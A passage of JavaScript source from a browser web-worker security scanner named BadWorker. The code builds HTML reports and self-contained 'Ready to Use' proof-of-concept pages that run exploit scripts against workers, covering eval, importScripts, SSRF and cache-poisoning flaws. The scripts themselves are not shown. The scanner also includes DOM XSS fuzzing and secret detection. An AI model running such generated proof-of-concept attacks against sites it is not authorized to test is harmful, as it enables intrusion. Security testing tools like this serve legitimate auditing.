  body{font-family:'Segoe UI',system-ui,monospace;background:#0a0a0f;color:#e2e8f0;min-height:100vh;padding:0}
  header{background:linear-gradient(135deg,#1a0a2e,#16213e);border-bottom:2px solid ${sevColor};padding:20px 28px}
  .badge{display:inline-block;padding:3px 10px;border-radius:4px;font-weight:700;font-size:.75rem;background:${sevColor}22;color:${sevColor};border:1px solid ${sevColor};margin-right:8px}
  h1{font-size:1.1rem;color:#e2e8f0;margin-top:8px;line-height:1.4}
  .meta{font-size:.78rem;color:#64748b;margin-top:6px}
  main{padding:20px 28px;display:grid;grid-template-columns:1fr 1fr;gap:16px;max-width:1400px}
  @media(max-width:900px){main{grid-template-columns:1fr}}
  section{background:#111827;border:1px solid #1e293b;border-radius:8px;padding:16px}
  section h2{font-size:.8rem;font-weight:700;text-transform:uppercase;letter-spacing:.08em;color:#64748b;margin-bottom:12px}
  .chain{font-size:.78rem;color:#94a3b8;line-height:1.8;word-break:break-all}
  .chain .node{background:#1e293b;padding:2px 8px;border-radius:3px;margin:2px 0;display:inline-block}
  .chain .arrow{color:#475569;margin:0 4px}
  pre{background:#0f172a;padding:12px;border-radius:6px;font-size:.75rem;color:#7dd3fc;overflow-x:auto;line-height:1.5;border:1px solid #1e293b;white-space:pre-wrap;word-break:break-all}
  .controls{display:flex;gap:10px;margin-bottom:12px;flex-wrap:wrap}
  button{padding:8px 18px;border:none;border-radius:6px;font-weight:700;font-size:.82rem;cursor:pointer;transition:.15s}
  #btnRun{background:${sevColor};color:#fff}
  #btnRun:hover{opacity:.85}
  #btnClear{background:#1e293b;color:#94a3b8}
  #btnClear:hover{background:#334155}
  #log{background:#0a0a0f;border:1px solid #1e293b;border-radius:6px;padding:12px;min-height:160px;max-height:300px;overflow-y:auto;font-size:.75rem;font-family:monospace;line-height:1.7}
  .log-line{color:#64748b}
  .log-err{color:#f87171}
  #result{margin-top:12px;padding:14px;border-radius:8px;display:none;border:2px solid}
  #result.success{background:#052e16;border-color:#16a34a;color:#86efac}
  #result.fail{background:#1c1917;border-color:#44403c;color:#a8a29e}
  #result h3{font-size:.85rem;font-weight:700;margin-bottom:8px}
  #result pre{background:#0a0a0f;border:none;color:#a3e635;font-size:.73rem}
  .config{margin-bottom:12px}
  .config label{font-size:.78rem;color:#64748b;display:block;margin-bottom:4px}
  .config input{width:100%;background:#0f172a;border:1px solid #334155;border-radius:4px;padding:6px 10px;color:#e2e8f0;font-size:.82rem;font-family:monospace}
  .config input:focus{outline:none;border-color:${sevColor}}
  .disclaimer{grid-column:1/-1;background:#1c0a0a;border:1px solid #7f1d1d;border-radius:6px;padding:12px 16px;font-size:.75rem;color:#fca5a5}
</style>
</head>
<body>
<header>
  <div>
    <span class="badge">${finding.severity}</span>
    <span class="badge" style="background:#1e293b;color:#94a3b8;border-color:#334155">${cwe}</span>
    <span class="badge" style="background:#1e293b;color:#94a3b8;border-color:#334155">PoC #${pocId}</span>
    <span class="badge" style="background:#1e293b;color:#94a3b8;border-color:#334155">BadWorker v3.9.10</span>
  </div>
  <h1>${title}</h1>
  <p class="meta">Target: <strong style="color:#38bdf8">${escTarget}</strong> &nbsp;·&nbsp; Sink: <strong style="color:#fb923c">${sinkFile}:${sinkLine}</strong> &nbsp;·&nbsp; ${template.label}</p>
</header>

<main>

  <section>
    <h2>⚙️ Configuration</h2>
    <div class="config">
      <label>Worker URL (detected automatically — edit if needed)</label>
      <input id="workerUrl" value="${escWorkerUrl}" />
    </div>
    <div class="controls">
      <button id="btnRun" onclick="runPoC()">▶ Run PoC</button>
      <button id="btnClear" onclick="clearLog()">✕ Clear</button>
    </div>
    <div id="log"><span class="log-line">Aguardando execução...</span></div>
    <div id="result">
      <h3 id="resultTitle"></h3>
      <pre id="resultData"></pre>
    </div>
  </section>

  <section>
    <h2>🧬 Taint Chain</h2>
    <div class="chain">
      ${(finding.taint_chain
          // Fallback seguro: se taint_chain estiver vazio, usa finding.source como string.
          // String() garante que undefined/null/object não quebrem o .replace() abaixo.
          || [String(finding.source ?? '(source unavailable)')]
        ).map(n => `<span class="node">${String(n).replace(/</g,'&lt;')}</span>`)
         .join('<span class="arrow">→</span>')}
    </div>
    ${chain ? `<p style="margin-top:12px;font-size:.75rem;color:#64748b">Full chain: <code style="color:#7dd3fc">${chain.replace(/</g,'&lt;')}</code></p>` : ''}

    <h2 style="margin-top:20px">📄 Vulnerable Code Snippet</h2>
    <pre>${snippet || '(snippet not available)'}</pre>

    <h2 style="margin-top:20px">📋 Finding Details</h2>
    <pre>${JSON.stringify({
      cwe:      finding.id,
      cvss:     finding.cvss,
      owasp:    finding.owasp,
      severity: finding.severity,
      impact:   finding.impact,
      status:   finding.status,
    }, null, 2)}</pre>
  </section>

  <div class="disclaimer">
    ⚠️ <strong>AUTHORIZED SECURITY TESTING ONLY.</strong>
    Este PoC foi gerado automaticamente pelo BadWorker Enterprise v3.9.10.
    Use exclusivamente em ambientes para os quais você possui permissão explícita de teste.
    Gerado em: ${new Date().toISOString()}
  </div>

</main>

<script>
const WORKER_URL = document.getElementById('workerUrl').value;

function log(msg, isErr = false) {
  const el   = document.getElementById('log');
  const line = document.createElement('div');
  line.className = isErr ? 'log-err' : 'log-line';
  line.textContent = '[' + new Date().toISOString().split('T')[1].split('.')[0] + '] ' + msg;
  el.appendChild(line);
  el.scrollTop = el.scrollHeight;
}

function showResult(title, data, success) {
  const el = document.getElementById('result');
  el.style.display = 'block';
  el.className = success ? 'success' : 'fail';
  document.getElementById('resultTitle').textContent = success ? '✅ ' + title : '❌ ' + title;
  document.getElementById('resultData').textContent  = JSON.stringify(data, null, 2);
}

function clearLog() {
  document.getElementById('log').innerHTML = '<span class="log-line">Log limpo.</span>';
  const r = document.getElementById('result');
  r.style.display = 'none';
  r.className = '';
}

async function runPoC() {
  const WORKER_URL = document.getElementById('workerUrl').value.trim();
  if (!WORKER_URL || WORKER_URL === '__WORKER_URL__') {
    log('⚠️ Insira a URL do worker antes de executar.', true);
    return;
  }
  document.getElementById('btnRun').disabled = true;
  document.getElementById('btnRun').textContent = '⏳ Running...';
  log('Iniciando PoC #${pocId} — ${cwe}...');
  log('Worker URL: ' + WORKER_URL);
  try {
    ${scriptBody.trim().split('\n').map(l => '    ' + l).join('\n')}
  } catch(err) {
    log('Erro inesperado: ' + err.message, true);
    showResult('ERROR', { error: err.message, stack: err.stack }, false);
  } finally {
    setTimeout(() => {
      document.getElementById('btnRun').disabled = false;
      document.getElementById('btnRun').textContent = '▶ Run PoC';
    }, 3000);
  }
}
</script>
</body>
</html>`;
  }

  _selectTemplate(finding) {
    const cwe   = (finding.id || '').toUpperCase();
    const title = (finding.title || '').toLowerCase();

    if (cwe === 'CWE-94' || title.includes('importscripts'))  return 'CWE-94-importScripts';
    if (cwe === 'CWE-95' || title.includes('eval') || title.includes('function')) return 'CWE-95-eval';
    if (cwe === 'CWE-918' && title.includes('fetch'))        return 'CWE-918-fetch';
    if (cwe === 'CWE-918')                                   return 'CWE-918-fetch';
    if (cwe === 'CWE-201' || title.includes('exfil'))        return 'CWE-201-postMessage';
    if (cwe === 'CWE-922' || title.includes('storage'))      return 'CWE-922-storage';
    if (cwe === 'CWE-755' || title.includes('crash') || title.includes('exception')) return 'CWE-755-crash';
    if (cwe === 'CWE-525' || title.includes('cache poisoning') || title.includes('caches.put')) return 'CWE-525-cachePoisoning';
    return 'CWE-346-noOrigin';
  }

  // ============================================================================
  // PHASE 4: REPORT GENERATION
  // ============================================================================
  async phase4_reporting() {
    log('═'.repeat(80), 'cyan');
    log('PHASE 4: REPORT GENERATION', 'bright', `${icons.report} `);
    log('═'.repeat(80), 'cyan');
    console.log('');

    mkdirSync(this.options.outputDir, { recursive: true });
    this.results.scan_metadata.end_time   = new Date().toISOString();
    this.results.scan_metadata.duration_ms = Date.now() - this.startTime;

    // JSON report
    const reportPath = join(this.options.outputDir, 'report.json');
    writeFileSync(reportPath, JSON.stringify(this.results, null, 2));
    log(`JSON report: ${reportPath}`, 'green', `${icons.check} `);

    // PoC generation (antes do HTML para que poc_files apareça no report)
    if (this.options.generatePoc) {
      this.generateAllPocs();
      if (this.results.poc_files.length > 0) {
        log(`PoC files: ${join(this.options.outputDir, 'poc/')}`, 'green', `${icons.check} `);
        log(`  ${this.results.poc_files.length} arquivo(s) gerado(s)`, 'dim');
      }
    }

    // HTML report
    if (this.options.htmlReport) {
      const htmlPath = join(this.options.outputDir, 'report.html');
      writeFileSync(htmlPath, this.generateHtmlReport());
      log(`HTML report: ${htmlPath}`, 'green', `${icons.check} `);
    }
  }

  generateHtmlReport() {
    const r = this.results;
    const allVulns = [...r.vulnerabilities.critical, ...r.vulnerabilities.active, ...r.vulnerabilities.latent];
    const scoreColor = r.security_score >= 80 ? '#22c55e' : r.security_score >= 50 ? '#f59e0b' : '#ef4444';

    const sevColor = (s) => ({
      CRITICAL: '#dc2626', HIGH: '#f97316', MEDIUM: '#eab308', LOW: '#3b82f6'
    }[s] || '#64748b');

    const vulnRows = allVulns.map(v => `
      <tr>
        <td><span class="badge badge-${(v.severity||'LOW').toLowerCase()}">${v.severity||'LOW'}</span></td>
        <td>${v.id||''}</td>
        <td>${v.title||''}</td>
        <td>${v.cvss??'-'}</td>
        <td>${v.status||'ACTIVE'}</td>
        <td class="desc">${v.description||''}</td>
      </tr>`).join('');

    const workerRows = r.workers.active.map(w => `
      <tr>
        <td>${w.type}</td>
        <td class="mono">${w.url||''}</td>
        <td>${w.isBlob?'✓ Blob':''} ${w.isDataURL?'✓ DataURL':''}</td>
      </tr>`).join('');

    const taintRows = (r.taint_findings||[]).map(tf => `
      <tr>
        <td><span class="badge badge-${(tf.severity||'MEDIUM').toLowerCase()}">${tf.severity}</span></td>
        <td class="mono" style="color:#f472b6">${tf.source}</td>
        <td style="color:#94a3b8;font-size:.78rem">${(tf.taint_chain||[]).join(' <span style="color:#475569">→</span> ')}</td>
        <td class="mono" style="color:#fb923c">${tf.sink_file||''}:${tf.sink_line||0}</td>
        <td><code style="font-size:.72rem;background:#0f172a;padding:2px 6px;border-radius:3px;color:#7dd3fc">${(tf.code_snippet||'').substring(0,100).replace(/</g,'&lt;')}</code></td>
      </tr>`).join('');

    const domXssRows = (r.dom_xss_findings||[]).map(f => `
      <tr>
        <td>
          <span class="badge badge-${f.sig_confirmed?'critical':'medium'}">
            ${f.sig_confirmed ? 'CONFIRMED' : 'OBSERVED'}
          </span>
        </td>
        <td style="color:#fb923c;font-family:monospace;font-size:.78rem">${f.sink||''}</td>
        <td class="desc">${f.title||''}</td>
        <td style="font-family:monospace;font-size:.72rem;color:#7dd3fc;word-break:break-all;max-width:260px">${(f.value_preview||'').replace(/</g,'&lt;').substring(0,120)}</td>
        <td style="color:#64748b;font-size:.72rem">${f.limitations||''}</td>
      </tr>`).join('');

    const pocRows = (r.poc_files||[]).map(p => `
      <tr>
        <td><span class="badge badge-${(p.severity||'LOW').toLowerCase()}">${p.severity}</span></td>
        <td>${p.cwe||''}</td>
        <td>${p.title||''}</td>
        <td><a href="poc/${p.filename}" target="_blank"
             style="color:#38bdf8;text-decoration:none;font-family:monospace;font-size:.78rem">
             📄 ${p.filename}</a></td>
      </tr>`).join('');

    const secretRows = (r.secret_findings||[]).map(sf => `
      <tr>
        <td><span class="badge badge-${(sf.severity||'HIGH').toLowerCase()}">${sf.severity}</span></td>
        <td style="color:#fcd34d;font-weight:600">${sf.name||''}</td>
        <td style="color:#94a3b8">${sf.service||''}</td>
        <td class="mono" style="color:#f472b6;letter-spacing:.04em">${sf.redacted_value||''}</td>
        <td class="mono" style="color:#fb923c">${sf.source_file||''}:${sf.line||0}${sf.in_comment?' <span style="color:#64748b">[comment]</span>':''}</td>
        <td class="desc">${sf.impact||''}</td>
      </tr>`).join('');

    return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>BadWorker Report – ${r.scan_metadata.target}</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
  body{font-family:'Segoe UI',system-ui,sans-serif;background:#0f172a;color:#e2e8f0;padding:24px}
  h1{font-size:1.6rem;font-weight:700;margin-bottom:4px;color:#38bdf8}
  h2{font-size:1.1rem;font-weight:600;margin:28px 0 10px;color:#94a3b8;text-transform:uppercase;letter-spacing:.05em}
  h2.taint{color:#f472b6}
  .meta{color:#64748b;font-size:.85rem;margin-bottom:24px}
  .score-box{display:inline-flex;align-items:center;gap:12px;background:#1e293b;border:1px solid #334155;border-radius:10px;padding:14px 22px;margin-bottom:28px}
  .score-num{font-size:2.4rem;font-weight:800;color:${scoreColor}}
  .score-label{font-size:.85rem;color:#94a3b8}
  .risk{font-size:1rem;font-weight:700;color:${scoreColor};margin-top:2px}
  table{width:100%;border-collapse:collapse;font-size:.82rem;margin-bottom:16px}
  th{background:#1e293b;padding:8px 12px;text-align:left;color:#94a3b8;font-weight:600;border-bottom:1px solid #334155}
  td{padding:8px 12px;border-bottom:1px solid #1e293b;vertical-align:top}
  tr:hover td{background:#1e293b55}
  .badge{display:inline-block;padding:2px 8px;border-radius:4px;font-weight:700;font-size:.75rem;text-transform:uppercase}
  .badge-critical{background:#450a0a;color:#fca5a5;border:1px solid #dc2626}
  .badge-high{background:#7f1d1d;color:#fca5a5}
  .badge-medium{background:#78350f;color:#fcd34d}
  .badge-low{background:#1e3a5f;color:#93c5fd}
  .mono{font-family:monospace;font-size:.78rem;word-break:break-all;color:#7dd3fc}
  .desc{color:#94a3b8;max-width:300px}
  .stat-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(130px,1fr));gap:12px;margin-bottom:28px}
  .stat{background:#1e293b;border:1px solid #334155;border-radius:8px;padding:14px;text-align:center}
  .stat-num{font-size:1.8rem;font-weight:800;color:#38bdf8}
  .stat-num.danger{color:#f472b6}
  .stat-lbl{font-size:.75rem;color:#64748b;margin-top:2px}
  .taint-box{background:#1a0a1e;border:1px solid #7e22ce;border-radius:8px;padding:16px;margin-bottom:28px}
  .taint-box p{color:#c084fc;font-size:.85rem;line-height:1.6}
  .footer{margin-top:32px;font-size:.75rem;color:#334155;text-align:center}
</style>
</head>
<body>
<h1>🔴 BadWorker Enterprise v3.9.10 – Security Report</h1>
<p class="meta">Target: <strong>${r.scan_metadata.target}</strong> &nbsp;|&nbsp;
${r.scan_metadata.start_time} &nbsp;|&nbsp;
${r.scan_metadata.scan_mode} &nbsp;|&nbsp;
Auth: <strong>${r.scan_metadata.auth_mode}</strong> &nbsp;|&nbsp;
Stealth: <strong>${r.scan_metadata.stealth_active?'ON':'OFF'}</strong></p>

<div class="score-box">
  <div><div class="score-num">${r.security_score}</div><div class="score-label">Security Score</div></div>
  <div><div class="risk">${r.risk_level} RISK</div><div class="score-label">Overall Assessment</div></div>
</div>

<div class="stat-grid">
  <div class="stat"><div class="stat-num danger">${r.vulnerabilities.critical.length}</div><div class="stat-lbl">Critical (Taint)</div></div>
  <div class="stat"><div class="stat-num">${r.workers.active.length}</div><div class="stat-lbl">Web Workers</div></div>
  <div class="stat"><div class="stat-num">${r.service_workers.length}</div><div class="stat-lbl">Service Workers</div></div>
  <div class="stat"><div class="stat-num">${r.shared_workers.length}</div><div class="stat-lbl">Shared Workers</div></div>
  <div class="stat"><div class="stat-num">${r.blob_workers.length}</div><div class="stat-lbl">Blob Workers</div></div>
  <div class="stat"><div class="stat-num">${r.message_channels.length}</div><div class="stat-lbl">MessageChannels</div></div>
  <div class="stat"><div class="stat-num">${r.broadcast_channels.length}</div><div class="stat-lbl">BroadcastChannels</div></div>
  <div class="stat"><div class="stat-num">${r.vulnerabilities.active.length}</div><div class="stat-lbl">Active Vulns</div></div>
  <div class="stat"><div class="stat-num">${r.vulnerabilities.latent.length}</div><div class="stat-lbl">Latent Findings</div></div>
  <div class="stat"><div class="stat-num danger">${(r.taint_findings||[]).length}</div><div class="stat-lbl">Taint Flows</div></div>
  <div class="stat"><div class="stat-num" style="color:#a78bfa">${(r.poc_files||[]).length}</div><div class="stat-lbl">PoCs Gerados</div></div>
  <div class="stat"><div class="stat-num" style="color:#fcd34d">${(r.secret_findings||[]).length}</div><div class="stat-lbl">Secrets</div></div>
  <div class="stat"><div class="stat-num" style="color:#f97316">${(r.dom_xss_findings||[]).filter(f=>f.sig_confirmed).length}</div><div class="stat-lbl">DOM XSS</div></div>
  <div class="stat"><div class="stat-num" style="color:#c084fc">${(r.broadcast_channel_findings||[]).filter(f=>f.sig_confirmed).length}</div><div class="stat-lbl">BC Echo</div></div>
  <div class="stat"><div class="stat-num" style="color:#22d3ee">${(r.sw_analysis||[]).length}</div><div class="stat-lbl">SWs Auditados</div></div>
  <div class="stat"><div class="stat-num" style="color:${(r.csp_analysis?.findings||[]).some(f=>f.severity==='HIGH') ? '#f87171' : (r.csp_analysis?.findings||[]).length > 0 ? '#fcd34d' : '#22c55e'}">${(r.csp_analysis?.findings||[]).filter(f=>f.severity!=='INFO').length}</div><div class="stat-lbl">CSP Issues</div></div>
  <div class="stat"><div class="stat-num" style="color:${(r.cors_findings||[]).length > 0 ? '#fb923c' : '#22c55e'}">${(r.cors_findings||[]).length}</div><div class="stat-lbl">CORS Findings</div></div>
</div>

${(() => {
  const cspF = r.csp_analysis?.findings || [];
  const policies = r.csp_analysis?.resolved_policies || [];
  const rawPols  = r.csp_analysis?.raw_policies || [];
  if (!r.csp_analysis) return '';

  const cspSevColor = cspF.some(f=>f.severity==='HIGH') ? '#dc2626'
                    : cspF.some(f=>f.severity==='MEDIUM') ? '#f59e0b'
                    : cspF.some(f=>f.severity==='LOW') ? '#3b82f6' : '#22c55e';
  const cspStatus = cspF.length === 0 ? '✅ Configurado corretamente'
                  : cspF.some(f=>f.severity==='HIGH') ? '🔴 Problemas críticos detectados'
                  : '⚠️ Avisos de configuração';

  const policyRows = policies.map(p => `
    <tr>
      <td><span style="background:#1e293b;padding:2px 8px;border-radius:3px;font-size:.72rem;color:#94a3b8;font-family:monospace">${p.source}</span></td>
      <td style="color:#7dd3fc;font-family:monospace;font-size:.78rem">${p.effectiveName || '<span style="color:#64748b">—</span>'}</td>
      <td style="font-family:monospace;font-size:.75rem;color:#e2e8f0;word-break:break-all">${(p.effectiveTokens||[]).join(' ') || '<span style="color:#64748b">—</span>'}</td>
      <td style="color:#64748b;font-size:.72rem;max-width:260px;word-break:break-all">${p.raw?.substring(0,120) || ''}${p.raw?.length > 120 ? '…' : ''}</td>
    </tr>`).join('');

  const cspFindingRows = cspF.filter(f=>f.severity!=='INFO').map(f => {
    const col = {HIGH:'#dc2626',MEDIUM:'#f59e0b',LOW:'#3b82f6'}[f.severity]||'#64748b';
    return `<tr>
      <td><span style="background:${col}22;color:${col};border:1px solid ${col};padding:2px 8px;border-radius:4px;font-size:.72rem;font-weight:700">${f.severity}</span></td>
      <td style="color:#e2e8f0">${f.title||''}</td>
      <td style="color:#94a3b8;max-width:280px;font-size:.78rem">${f.description?.substring(0,200)||''}…</td>
      <td style="color:#fca5a5;font-size:.75rem">${f.impact?.substring(0,120)||''}</td>
      <td style="color:#64748b;font-size:.72rem">${f.legacy_note ? '⚠️ CSP L3 note' : ''}</td>
    </tr>`;
  }).join('');

  return `
<h2 style="color:#38bdf8">🛡️ CSP Analysis — worker-src / child-src / script-src</h2>
<div style="background:#001a2e;border:1px solid #0369a1;border-radius:8px;padding:12px 16px;margin-bottom:16px;font-size:.8rem;color:#bae6fd">
  Análise de Content-Security-Policy via <strong>HTTP Header</strong> e <strong>&lt;meta&gt; tags</strong> (merge aditivo — CSP Level 3 §7.1).
  Status: <strong style="color:${cspSevColor}">${cspStatus}</strong> &nbsp;|&nbsp;
  Políticas detectadas: <strong>${rawPols.length}</strong> &nbsp;|&nbsp;
  Issues: <strong style="color:${cspSevColor}">${cspF.filter(f=>f.severity!=='INFO').length}</strong>
</div>
${policies.length > 0 ? `
<table style="margin-bottom:12px">
  <thead><tr><th>Fonte</th><th>Diretiva Efetiva</th><th>Tokens</th><th>Raw (resumo)</th></tr></thead>
  <tbody>${policyRows}</tbody>
</table>` : '<p style="color:#64748b;padding:8px 0;font-size:.82rem">Nenhuma política CSP detectada.</p>'}
${cspFindingRows ? `
<table>
  <thead><tr><th>Severity</th><th>Finding</th><th>Description</th><th>Impact</th><th>Notes</th></tr></thead>
  <tbody>${cspFindingRows}</tbody>
</table>` : ''}`;
})()}

${(() => {
  const cors = r.cors_findings || [];
  if (cors.length === 0) return '';
  const corsRows = cors.map(f => {
    const col = {HIGH:'#dc2626',MEDIUM:'#f59e0b',LOW:'#3b82f6'}[f.severity]||'#64748b';
    const hdrs = Object.entries(f.headers||{})
      .map(([k,v]) => `<code style="font-size:.7rem;background:#0f172a;padding:1px 5px;border-radius:3px;color:#7dd3fc;display:block">${k}: ${v}</code>`)
      .join('');
    return `<tr>
      <td><span style="background:${col}22;color:${col};border:1px solid ${col};padding:2px 8px;border-radius:4px;font-size:.72rem;font-weight:700">${f.severity}</span></td>
      <td style="color:#fb923c;font-family:monospace;font-size:.75rem;max-width:160px;word-break:break-all">${f.script_url?.split('/').pop()||''}</td>
      <td style="color:#94a3b8;font-size:.72rem">${f.script_type||''}</td>
      <td style="color:#e2e8f0;font-size:.78rem">${f.title||''}</td>
      <td>${hdrs}</td>
      <td style="color:#64748b;font-size:.72rem;max-width:200px">${f.browser_behavior||f.impact?.substring(0,100)||''}</td>
    </tr>`;
  }).join('');
  return `
<h2 style="color:#fb923c">🌐 CORS Analysis — Worker Scripts</h2>
<div style="background:#1a0d00;border:1px solid #c2410c;border-radius:8px;padding:12px 16px;margin-bottom:16px;font-size:.8rem;color:#fed7aa">
  Cabeçalhos CORS inspecionados nas respostas dos scripts de Workers e Service Workers baixados.
  Análise realizada via <strong>res.headers.get()</strong> (Fetch API — case-insensitive por spec).
  <br><strong style="color:#f97316">${cors.filter(f=>f.severity==='HIGH').length} HIGH</strong> &nbsp;
  <strong style="color:#f59e0b">${cors.filter(f=>f.severity==='MEDIUM').length} MEDIUM</strong> &nbsp;
  <strong style="color:#3b82f6">${cors.filter(f=>f.severity==='LOW').length} LOW</strong>
</div>
<table>
  <thead>
    <tr><th>Severity</th><th>Script</th><th>Type</th><th>Finding</th><th>Headers</th><th>Impact / Browser</th></tr>
  </thead>
  <tbody>${corsRows}</tbody>
</table>`;
})()}

${(r.secret_findings||[]).length > 0 ? `
<h2 style="color:#fcd34d">🔑 Secret Scanner – Hardcoded Credentials</h2>
<div style="background:#1a1500;border:1px solid #854d0e;border-radius:8px;padding:12px 16px;margin-bottom:16px;font-size:.8rem;color:#fde68a">
  Credentials abaixo foram detectadas hardcoded no código de workers.
  Os valores foram <strong>mascarados</strong> neste relatório.
  Reporte imediatamente ao time de segurança e rotacione todas as keys afetadas.
</div>
<table>
  <thead>
    <tr>
      <th>Severity</th><th>Type</th><th>Service</th>
      <th>Redacted Value</th><th>Location</th><th>Impact</th>
    </tr>
  </thead>
  <tbody>${secretRows}</tbody>
</table>` : ''}

${(r.taint_findings||[]).length > 0 ? `
<h2 class="taint">🧬 Taint Analysis – Confirmed Data Flows</h2>
<div class="taint-box">
  <p>Os findings abaixo foram identificados por rastreamento de fluxo de variáveis (taint analysis).
  Cada linha representa um caminho confirmado de dado controlável pelo atacante
  até um sink perigoso, com a cadeia de propagação completa.</p>
</div>
<table>
  <thead>
    <tr>
      <th>Severity</th>
      <th>Source (tainted input)</th>
      <th>Propagation Chain</th>
      <th>Sink location</th>
      <th>Code snippet</th>
    </tr>
  </thead>
  <tbody>${taintRows}</tbody>
</table>` : ''}

${(r.sw_analysis||[]).length > 0 ? `
<h2 style="color:#22d3ee">⚙️ Service Worker Analysis</h2>
<div style="background:#001a1f;border:1px solid #0e7490;border-radius:8px;padding:12px 16px;margin-bottom:16px;font-size:.8rem;color:#a5f3fc">
  Scripts de Service Worker auditados com pipeline completo: Taint Engine + Secret Scanner + Análise Estática.
  A coluna <strong>Target</strong> indica se foi possível inspecionar o SW em runtime via Puppeteer target API.
</div>
<table>
  <thead>
    <tr>
      <th>URL</th><th>Scope</th><th>Cache Keys</th>
      <th>Vulns</th><th>Secrets</th><th>Taint</th><th>Target</th><th>Script</th>
    </tr>
  </thead>
  <tbody>
    ${(r.sw_analysis||[]).map(sw => `
    <tr>
      <td class="mono" style="color:#38bdf8;max-width:200px;word-break:break-all">${sw.url||''}</td>
      <td class="mono" style="color:#94a3b8;font-size:.72rem">${sw.scope||'—'}</td>
      <td style="color:#67e8f9;font-size:.75rem">${(sw.cache_keys||[]).length > 0 ? (sw.cache_keys||[]).join(', ') : '—'}</td>
      <td style="color:${(sw.vulnerabilities||[]).length > 0 ? '#f87171' : '#22c55e'};font-weight:700">${(sw.vulnerabilities||[]).length}</td>
      <td style="color:${(sw.secrets||[]).length > 0 ? '#fcd34d' : '#22c55e'};font-weight:700">${(sw.secrets||[]).length}</td>
      <td style="color:${(sw.taint_findings||[]).length > 0 ? '#f472b6' : '#22c55e'};font-weight:700">${(sw.taint_findings||[]).length}</td>
      <td>${sw.target_inspected ? '<span style="color:#22c55e">✓</span>' : '<span style="color:#64748b">—</span>'}</td>
      <td>${sw.local_path ? `<a href="${sw.local_path}" style="color:#38bdf8;font-size:.75rem;font-family:monospace">📄 ${sw.local_path.split('/').pop()}</a>` : '—'}</td>
    </tr>`).join('')}
  </tbody>
</table>` : ''}

<h2>All Vulnerabilities</h2>
${allVulns.length===0
  ? '<p style="color:#22c55e;padding:12px 0">✅ No vulnerabilities found.</p>'
  : `<table>
  <thead><tr><th>Severity</th><th>ID</th><th>Title</th><th>CVSS</th><th>Status</th><th>Description</th></tr></thead>
  <tbody>${vulnRows}</tbody>
</table>`}

${(r.poc_files||[]).length > 0 ? `
<h2 style="color:#a78bfa">💣 PoC Files – Ready to Use</h2>
<div style="background:#0f0a1e;border:1px solid #6d28d9;border-radius:8px;padding:12px 16px;margin-bottom:16px;font-size:.8rem;color:#c4b5fd">
  Cada PoC abaixo é um arquivo HTML auto-contido. Abra no browser, confirme a URL do worker e clique em <strong>Run PoC</strong>.
</div>
<table>
  <thead><tr><th>Severity</th><th>CWE</th><th>Finding</th><th>PoC File</th></tr></thead>
  <tbody>${pocRows}</tbody>
</table>` : ''}

${(r.broadcast_channel_findings||[]).filter(f=>f.finding !== 'BC-POST-ERROR').length > 0 ? `
<h2 style="color:#c084fc">📡 BroadcastChannel Fuzzing – Active Results</h2>
<div style="background:#160a2a;border:1px solid #7e22ce;border-radius:8px;padding:12px 16px;margin-bottom:16px;font-size:.8rem;color:#e9d5ff">
  Resultados do fuzzing ativo de BroadcastChannels.
  <strong>BC-ECHO-SIG</strong> = assinatura do fuzzer retornou pelo canal (listener ativo sem sanitização).
  <strong>BC-ACCESSIBLE</strong> = canal alcançável por qualquer contexto da mesma origem.
  Se BC-ECHO-SIG coincidir com DOM XSS confirmado, o finding é escalado para CRITICAL.
</div>
<table>
  <thead>
    <tr>
      <th>Canal</th><th>Finding</th><th>Severity</th><th>Payload</th><th>Sig Confirmed</th><th>Echo Data</th>
    </tr>
  </thead>
  <tbody>
    ${(r.broadcast_channel_findings||[])
      .filter(f => f.finding !== 'BC-POST-ERROR')
      .map(f => {
        const sev   = f.severity || 'LOW';
        const sCol  = {CRITICAL:'#dc2626',HIGH:'#f97316',MEDIUM:'#eab308',LOW:'#3b82f6'}[sev]||'#64748b';
        const echo  = f.echo_data ? JSON.stringify(f.echo_data).substring(0,80).replace(/</g,'&lt;') : '—';
        return `<tr>
          <td style="color:#c084fc;font-family:monospace;font-size:.8rem">${f.channel_name||''}</td>
          <td><code style="background:#1e293b;padding:2px 6px;border-radius:3px;font-size:.72rem;color:#a78bfa">${f.finding||''}</code></td>
          <td><span style="background:${sCol}22;color:${sCol};border:1px solid ${sCol};padding:2px 8px;border-radius:4px;font-size:.72rem;font-weight:700">${sev}</span></td>
          <td style="color:#94a3b8;font-size:.75rem">${f.payload_name||'—'}</td>
          <td style="text-align:center">${f.sig_confirmed ? '<span style="color:#22c55e;font-weight:700">✓</span>' : '<span style="color:#475569">—</span>'}</td>
          <td style="font-family:monospace;font-size:.72rem;color:#7dd3fc;word-break:break-all;max-width:260px">${echo}</td>
        </tr>`;
      }).join('')}
  </tbody>
</table>` : ''}

${(r.dom_xss_findings||[]).length > 0 ? `
<h2 style="color:#f97316">🌐 DOM XSS Reverse Flow – Runtime Detections</h2>
<div style="background:#1a0d00;border:1px solid #c2410c;border-radius:8px;padding:12px 16px;margin-bottom:16px;font-size:.8rem;color:#fed7aa">
  Findings detectados em tempo real via hooks de property descriptor nos sinks de DOM da main thread.
  <strong>CONFIRMED</strong> = assinatura do fuzzer encontrada no sink (exploitação verificada em runtime).
  <strong>OBSERVED</strong> = sink ativado, mas sem assinatura — requer análise manual.
  <br><em style="color:#9a3412">Limitações: same-origin only; SPAs com React/Vue/Angular podem ter falsos negativos; shadow DOM não coberto.</em>
</div>
<table>
  <thead>
    <tr>
      <th>Status</th><th>Sink</th><th>Finding</th><th>Value Preview</th><th>Limitations</th>
    </tr>
  </thead>
  <tbody>${domXssRows}</tbody>
</table>` : ''}

<h2>Detected Workers</h2>
${r.workers.active.length===0
  ? '<p style="color:#64748b;padding:12px 0">None detected.</p>'
  : `<table>
  <thead><tr><th>Type</th><th>URL / Script</th><th>Flags</th></tr></thead>
  <tbody>${workerRows}</tbody>
</table>`}

<div class="footer">Generated by BadWorker Enterprise v3.9.10 – FOR AUTHORIZED SECURITY TESTING ONLY</div>
</body>
</html>`;
  }

  // ============================================================================
  // UNIFIED SCAN (FIX: único método scan(), sem duplicata)
  // ============================================================================
  async scan() {
    try {
      await this.phase1_detection();  // inclui phase1_5 (SW inspection) internamente
      if (this.options.staticAnalysis) {
        await this.phase2_staticAnalysis();
      }
      await this.phase3_analysis();
      await this.phase4_reporting();
    } catch (error) {
